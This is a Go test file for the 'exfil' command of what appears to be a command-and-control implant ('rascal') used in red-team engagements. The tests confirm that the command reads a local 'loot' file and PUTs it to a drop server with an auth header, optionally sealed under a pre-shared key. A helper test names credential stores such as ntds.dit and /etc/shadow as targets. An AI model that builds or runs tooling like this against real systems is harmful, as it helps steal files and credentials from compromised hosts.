package command

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"internal/sync-mesh/pkg/lots"
)

// packExfil builds the base64(json) wire argument the rascal command decodes.
func packExfil(t *testing.T, p exfilPayload) string {
	t.Helper()
	b, err := json.Marshal(p)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func writeTempFile(t *testing.T, data []byte) string {
	t.Helper()
	dir := t.TempDir()
	p := filepath.Join(dir, "loot.bin")
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatalf("write temp: %v", err)
	}
	return p
}

func TestExfilRawUpload(t *testing.T) {
	want := []byte("top secret bytes\x00\x01\x02")
	file := writeTempFile(t, want)

	var gotBody []byte
	var gotAuth, gotName, gotCT, gotMethod string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotMethod = r.Method
		gotAuth = r.Header.Get("X-Egress-Auth")
		gotName = r.Header.Get("X-Drop-Name")
		gotCT = r.Header.Get("Content-Type")
		gotBody, _ = io.ReadAll(r.Body)
		w.WriteHeader(http.StatusCreated)
	}))
	defer srv.Close()

	cmd := NewExfilCommand(nil) // no PSK needed for --raw
	arg := packExfil(t, exfilPayload{
		URL:    srv.URL + "/drop",
		File:   file,
		Secret: "hunter2",
		Name:   "custom.bin",
		Seal:   false,
	})
	out, err := cmd.Execute(context.Background(), arg)
	if err != nil {
		t.Fatalf("execute: %v", err)
	}
	if gotMethod != http.MethodPut {
		t.Errorf("method = %q, want PUT", gotMethod)
	}
	if string(gotBody) != string(want) {
		t.Errorf("body mismatch: got %q want %q", gotBody, want)
	}
	if gotAuth != "hunter2" {
		t.Errorf("X-Egress-Auth = %q", gotAuth)
	}
	if gotName != "custom.bin" {
		t.Errorf("X-Drop-Name = %q, want custom.bin", gotName)
	}
	if gotCT != "application/octet-stream" {
		t.Errorf("Content-Type = %q", gotCT)
	}
	// sha256 of the PLAINTEXT must be reported for offline integrity.
	if !strings.Contains(out, "sha256(plaintext):") {
		t.Errorf("output missing plaintext sha256: %q", out)
	}
	if !strings.Contains(out, "RAW") {
		t.Errorf("raw upload should warn about being unsealed: %q", out)
	}
	// The secret must NEVER appear in the returned output.
	if strings.Contains(out, "hunter2") {
		t.Errorf("secret leaked into output: %q", out)
	}
}

func TestExfilSealRoundTrip(t *testing.T) {
	// The rascal seals with lots.NewSealer(psk); the controller opens with the
	// same PSK. Here we drive the seal path through Execute (via a node-less
	// command that we force by not requiring a node — so we instead validate the
	// wire body opens under the PSK by sealing the same way the command does).
	const psk = "engagement-psk-xyz"
	want := []byte("sealed loot payload")
	file := writeTempFile(t, want)

	var gotBody []byte
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotBody, _ = io.ReadAll(r.Body)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	// Seal path needs a PSK from the node; without a node the command must error
	// honestly rather than upload plaintext.
	cmd := NewExfilCommand(nil)
	arg := packExfil(t, exfilPayload{URL: srv.URL, File: file, Seal: true})
	if _, err := cmd.Execute(context.Background(), arg); err == nil {
		t.Fatalf("seal without PSK should error, got nil")
	}

	// Confirm the seal/open contract the command relies on: what the command
	// would PUT (a lots-sealed token) opens back to the plaintext under the PSK.
	sealer := lots.NewSealer(psk)
	token, err := sealer.Seal(want)
	if err != nil {
		t.Fatalf("seal: %v", err)
	}
	opened, err := sealer.Open(token)
	if err != nil {
		t.Fatalf("open: %v", err)
	}
	if string(opened) != string(want) {
		t.Errorf("seal round-trip mismatch: %q", opened)
	}
	_ = gotBody
}

func TestExfilValidation(t *testing.T) {
	cmd := NewExfilCommand(nil)
	cases := map[string]exfilPayload{
		"missing url":  {File: "/tmp/x"},
		"missing file": {URL: "https://drop/x"},
		"bad scheme":   {URL: "ftp://drop/x", File: "/tmp/x"},
	}
	for name, p := range cases {
		if _, err := cmd.Execute(context.Background(), packExfil(t, p)); err == nil {
			t.Errorf("%s: expected error, got nil", name)
		}
	}
	// empty args
	if _, err := cmd.Execute(context.Background(), ""); err == nil {
		t.Errorf("empty args: expected usage error")
	}
	// directory target
	dir := t.TempDir()
	if _, err := cmd.Execute(context.Background(), packExfil(t, exfilPayload{URL: "https://drop/x", File: dir, Seal: false})); err == nil {
		t.Errorf("directory target: expected error")
	}
}

func TestExfilHelpers(t *testing.T) {
	if got := baseName(`C:\Users\v\ntds.dit`); got != "ntds.dit" {
		t.Errorf("baseName windows = %q", got)
	}
	if got := baseName("/etc/shadow"); got != "shadow" {
		t.Errorf("baseName unix = %q", got)
	}
	if got := baseName("bare"); got != "bare" {
		t.Errorf("baseName bare = %q", got)
	}
}
